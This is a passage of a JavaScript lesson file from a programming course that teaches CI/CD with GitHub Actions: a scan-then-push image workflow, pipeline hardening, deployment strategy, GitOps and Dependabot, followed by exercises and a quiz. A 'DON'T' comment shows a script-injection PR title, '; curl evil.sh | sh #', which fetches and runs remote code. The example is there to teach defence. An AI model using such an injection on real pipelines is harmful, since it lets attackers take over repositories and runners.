  image:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write                          # required to push to GitHub Container Registry
    env:
      REGISTRY: ghcr.io
      IMAGE_NAME: §{{ github.repository }}      # NOTE: GHCR requires lowercase names
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-java@v6
        with: { distribution: temurin, java-version: '25', cache: maven }
      - run: ./mvnw -B -DskipTests package                          # the jar was already tested in the CI workflow

      - uses: docker/setup-buildx-action@v4
      - name: Log in to GHCR
        uses: docker/login-action@v4
        with:
          registry: §{{ env.REGISTRY }}
          username: §{{ github.actor }}
          password: §{{ secrets.GITHUB_TOKEN }}                     # built-in token, expires when the job ends
      - name: Generate tags and labels
        id: meta
        uses: docker/metadata-action@<pin-by-commit-SHA-or-vN>
        with:
          images: §{{ env.REGISTRY }}/§{{ env.IMAGE_NAME }}
          tags: |
            type=sha                                                # tag by commit: immutable, traceable
            type=semver,pattern={{version}}                         # v1.2.3 → 1.2.3 (when a tag is pushed)
      - name: Build the image (not pushed yet) for scanning
        uses: docker/build-push-action@v7
        with:
          context: .
          load: true                                                # load into local docker for scanning
          tags: scan-me:§{{ github.sha }}
      - name: Scan for vulnerabilities with Trivy
        uses: aquasecurity/trivy-action@v0.36.0
        with:
          image-ref: scan-me:§{{ github.sha }}
          format: table
          exit-code: '1'                                            # serious vulnerabilities make the job FAIL
          ignore-unfixed: true
          severity: CRITICAL,HIGH
      - name: Push the image (only if the scan passed)
        uses: docker/build-push-action@v7
        with:
          context: .
          push: true
          tags: §{{ steps.meta.outputs.tags }}
          labels: §{{ steps.meta.outputs.labels }}
`, { lang: 'yaml', title: '.github/workflows/publish.yml' }),
        ul([
          '<strong>Least privilege:</strong> <code>packages: write</code> + <code>contents: read</code> is enough to push to GHCR. Do not grant more.',
          '<strong>Scan <em>before</em> pushing</strong> (or block deployment if the scan fails): an image with serious vulnerabilities should not reach a shared registry. Trivy defaults to <code>exit-code: 0</code> (report only); set <code>1</code> to fail the pipeline. You can also export SARIF to GitHub\'s Security tab (<code>github/codeql-action/upload-sarif</code>).',
          '<strong><code>docker/metadata-action</code></strong> generates tags/labels: tag by <strong>commit SHA</strong> (immutable, traceable) and by <strong>version</strong> when a <code>v1.2.3</code> tag is pushed. The GitHub docs pin this action by SHA; get the latest SHA/tag from its repository.',
          '<strong>Provenance attestation:</strong> GitHub has <code>actions/attest</code> to sign a statement that "this image was built by this workflow" (needs the extra permissions <code>attestations: write</code> and <code>id-token: write</code>): useful for the supply chain.',
          'You can replace the build steps with <code>./mvnw spring-boot:build-image</code> (Buildpacks, lesson 64): Linux runners have Docker so it works.',
        ]),

        h('4. Pipeline security'),
        p('A CI/CD pipeline has write access to the registry and sometimes to production: it is an <strong>attractive attack target</strong>. The principles (following GitHub\'s hardening guide):'),
        table(['Principle', 'How'], [
          ['<strong>Least privilege for <code>GITHUB_TOKEN</code></strong>', 'Set <code>permissions: contents: read</code> at the workflow level, then <em>raise it per job</em> only when needed (<code>packages: write</code>…)'],
          ['<strong>Pin third-party actions</strong>', 'Use the <strong>full commit SHA</strong> instead of a tag (a tag can be moved if the action\'s repository is compromised); add a tag comment (<code>@&lt;sha&gt; # v6</code>) so Dependabot can still update it'],
          ['<strong>Secrets</strong>', 'Use <code>secrets.*</code>, never put them in the workflow file; do not use a whole JSON/YAML blob as a single secret (hard to mask in logs); use <code>::add-mask::</code> for derived values; rotate immediately if leaked'],
          ['<strong>Prevent script injection</strong>', 'Do not interpolate untrusted data (<code>github.event.pull_request.title</code>, branch names…) directly into <code>run:</code>; pass it through an <code>env:</code> variable and then use <code>"$VAR"</code>'],
          ['<strong>Be careful with <code>pull_request_target</code> / <code>workflow_run</code></strong>', 'They run with write permissions and access to secrets. <strong>Never check out code from a PR (fork) in these triggers</strong>: that is the "pwn request" attack that takes over the repository'],
          ['<strong>OIDC instead of long-lived keys</strong>', 'To deploy to a cloud, grant <code>id-token: write</code> and let the provider trust the workflow\'s identity and issue a short-lived token for a single job: no long-lived access keys stored in secrets'],
          ['<strong>Environments with approvals</strong>', '<code>environment: production</code> with <em>required reviewers</em>: the environment\'s secrets are only available after a reviewer approves'],
        ]),
        code(J`
# DON'T: inject untrusted data directly into a shell command
- run: echo "PR: §{{ github.event.pull_request.title }}"       # a PR title of "; curl evil.sh | sh #" would be executed!

# DO: pass it through an environment variable
- env:
    TITLE: §{{ github.event.pull_request.title }}
  run: echo "PR: $TITLE"
`, { lang: 'yaml' }),
        code(J`
# Deploy to the cloud with OIDC (no long-lived keys stored)
permissions:
  id-token: write              # lets the workflow request an OIDC token
  contents: read
jobs:
  deploy:
    environment: production    # requires an approver (configured in Settings → Environments)
    runs-on: ubuntu-latest
    steps:
      # then use the provider's login action (AWS/Azure/GCP) with a role/identity that trusts this repository
      - run: echo "log in with OIDC, then deploy"
`, { lang: 'yaml' }),
        warn('<strong>OIDC trust configuration must be strict:</strong> only allow <em>exactly the right repository and branch/environment</em> to assume the deployment role. The OIDC subject (<code>sub</code>) pattern has also changed for recently created repositories (the owner and repository IDs were added): do not copy a trust policy from an old article without checking it against the current GitHub and provider documentation.'),

        h('5. Deployment strategy'),
        table(['Aspect', 'Practice'], [
          ['<strong>Environments</strong>', '<code>dev</code> → <code>staging</code> (as close to production as possible) → <code>production</code>; differing configuration comes through environment variables/ConfigMaps, <em>not</em> through rebuilding'],
          ['<strong>Versioning</strong>', 'Create a Git tag <code>v1.4.2</code> (Semantic Versioning); tag the image with the same version + commit SHA; write <em>release notes</em> (can be generated from Conventional Commits, lesson 25)'],
          ['<strong>Approval</strong>', 'Automatic to staging; production through <em>environment protection</em> (reviewers), or fully automatic if the test suite and monitoring are trustworthy enough'],
          ['<strong>Smoke test</strong>', 'After each deployment call a few key endpoints (<code>/actuator/health</code>, one read flow, one small write flow) to know the new version is alive'],
          ['<strong>Rollback</strong>', 'Must be <em>fast and rehearsed</em>: redeploy the previous version\'s image (<code>kubectl rollout undo</code>, lesson 67). DB migrations must be <strong>backward compatible</strong> so an application rollback is feasible (lesson 42: expand → migrate → contract)'],
          ['<strong>Feature flags</strong>', 'Separate <em>deployment</em> (code reaches production) from <em>release</em> (users see it): reduces the risk of each deploy'],
          ['<strong>Update strategy</strong>', 'Rolling update (the Kubernetes default), blue/green, canary: see lesson 67'],
        ]),
        h3('GitOps'),
        p('Instead of a pipeline that "pushes" deployment commands directly, <strong>GitOps</strong> treats a Git repository as the <em>source of truth</em> for the cluster\'s desired state (the Kubernetes manifests). An agent inside the cluster (Argo CD, Flux) <em>pulls</em> and syncs that state:'),
        code(J`
CI (build + test + push image version 1.4.2)
   └─► update the "deploy-config" repo: image: library-api:1.4.2   (one commit/PR → reviewed, with history, rollback = git revert)
          └─► Argo CD / Flux detects the change ─► syncs it into the Kubernetes cluster
`, { lang: 'text' }),
        ul([
          'Benefits: every change has <strong>review and history</strong>; rollback is <code>git revert</code>; the cluster self-heals if it is changed unexpectedly (drift); CI needs no credentials for the cluster.',
          'Costs: one more component to operate and one more configuration repository. For a small system, a simple push pipeline is enough; GitOps pays off with many services/environments.',
        ]),

        h('6. Dependabot and the supply chain'),
        code(J`
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: "maven"                 # Java libraries (lesson 24)
    directory: "/"
    schedule:
      interval: "weekly"
  - package-ecosystem: "github-actions"        # the actions in your workflows themselves
    directory: "/"
    schedule:
      interval: "weekly"
  - package-ecosystem: "docker"                # base images in the Dockerfile
    directory: "/"
    schedule:
      interval: "weekly"
`, { lang: 'yaml' }),
        ul([
          'Dependabot opens PRs to update dependencies; <strong>the CI pipeline checks those PRs automatically</strong>: with a good test suite (lessons 59–60) you can trust merging them.',
          'Security updates (for known vulnerabilities) are proposed immediately, without waiting for the schedule.',
          'Combine with: image scanning/Trivy, dependency scanning, <strong>SBOM</strong> (lesson 64), and (if enabled) GitHub code scanning to catch vulnerabilities right in the PR.',
        ]),
        note('In GitLab repositories the idea is identical but the syntax is <code>.gitlab-ci.yml</code> (stages, jobs, <code>image:</code>, <code>services:</code>). The concepts you learned here (caching, least privilege, scanning, environments, approvals) apply to every CI system.'),
      ],
      summary: [
        'CI: build + test every change; CD: package and deploy; build once, deploy many times; branch protection.',
        'GitHub Actions: <code>setup-java</code> (Temurin 25) + <code>cache: maven</code> + <code>./mvnw -B verify</code> + report upload; Linux runners have Docker for Testcontainers.',
        'Images: tag by commit SHA/version, scan with Trivy before pushing, push to GHCR with minimal <code>packages: write</code>.',
        'Pipeline security: least privilege, pin actions by SHA, handle secrets properly, prevent script injection, avoid <code>pull_request_target</code> with fork code, OIDC, environments with reviewers.',
        'Deployment: multiple environments, meaningful versions, smoke tests, fast rollback (backward-compatible migrations); GitOps for many services/environments.',
      ],
      exercises: [
        { title: 'CI workflow', desc: 'Write <code>.github/workflows/ci.yml</code> running <code>./mvnw -B verify</code> with Java 25, Maven caching and test report upload. Add <code>concurrency</code> and <code>timeout-minutes</code>. Open a PR with a failing test and confirm the red check blocks merging (enable branch protection).', hint: 'If <code>mvnw</code> reports permission denied: <code>git update-index --chmod=+x mvnw</code>.' },
        { title: 'Build, scan, push an image', desc: 'Write the publish workflow from the template: build the image, scan with Trivy (<code>exit-code: 1</code> with CRITICAL/HIGH), then push to GHCR. Deliberately use an old base image with vulnerabilities to see the pipeline block it.', hint: 'If the repository name has uppercase letters, lowercase the image name (GHCR requires it).' },
        { title: 'Workflow security review', desc: 'For your two workflows: (1) set minimal <code>permissions</code>; (2) pin every action by SHA with a tag comment; (3) find and fix every place that interpolates <code>github.event.*</code> into <code>run:</code>; (4) check that <code>pull_request_target</code> is not used.', hint: 'Add Dependabot for <code>github-actions</code> so the SHAs are updated automatically.' },
        { title: 'Design a CD pipeline', desc: 'Draw the pipeline from commit to production for Library: stages, environments, approvals, smoke tests, rollback. State clearly: which image moves through the environments, who approves, how to return to the previous version in under 5 minutes, and which DB migrations would make a rollback infeasible.', hint: 'Pay attention to "build once, deploy many times" and backward-compatible migrations (lesson 42).' },
      ],
      quiz: [
        { q: 'What does the principle "build once, deploy many times" mean?', options: ['Only deploy once a week', 'Build the image once; that same image (same digest) goes through staging and production, with differences supplied by external configuration', 'There is only one environment', 'No tests are needed'], answer: 1, explain: 'Rebuilding per environment creates hard-to-detect differences between what was tested and what runs for real.' },
        { q: 'Why should you not interpolate <code>github.event.pull_request.title</code> directly into <code>run:</code>?', options: ['It is slow', 'An attacker can set a title containing shell commands and it gets executed on the runner (script injection)', 'It does not compile', 'GitHub forbids it'], answer: 1, explain: 'Pass it through an environment variable and use "$VAR" so the data is not interpreted as code.' },
        { q: 'What is the main benefit of OIDC when deploying to the cloud?', options: ['Faster deployment', 'No long-lived access keys stored in secrets: the workflow receives a short-lived token for exactly one job', 'No IAM needed', 'Automatic rollback'], answer: 1, explain: 'It reduces the impact of a leak because there is no long-lived secret to leak.' },
        { q: 'What most obstructs an application rollback?', options: ['Docker cache', 'Database migrations that are not backward compatible with the previous version', 'A long image name', 'The number of tests'], answer: 1, explain: 'Use the expand → migrate → contract pattern (lesson 42) so every version can still run against the current schema.' },
      ],
    },

  });
})();
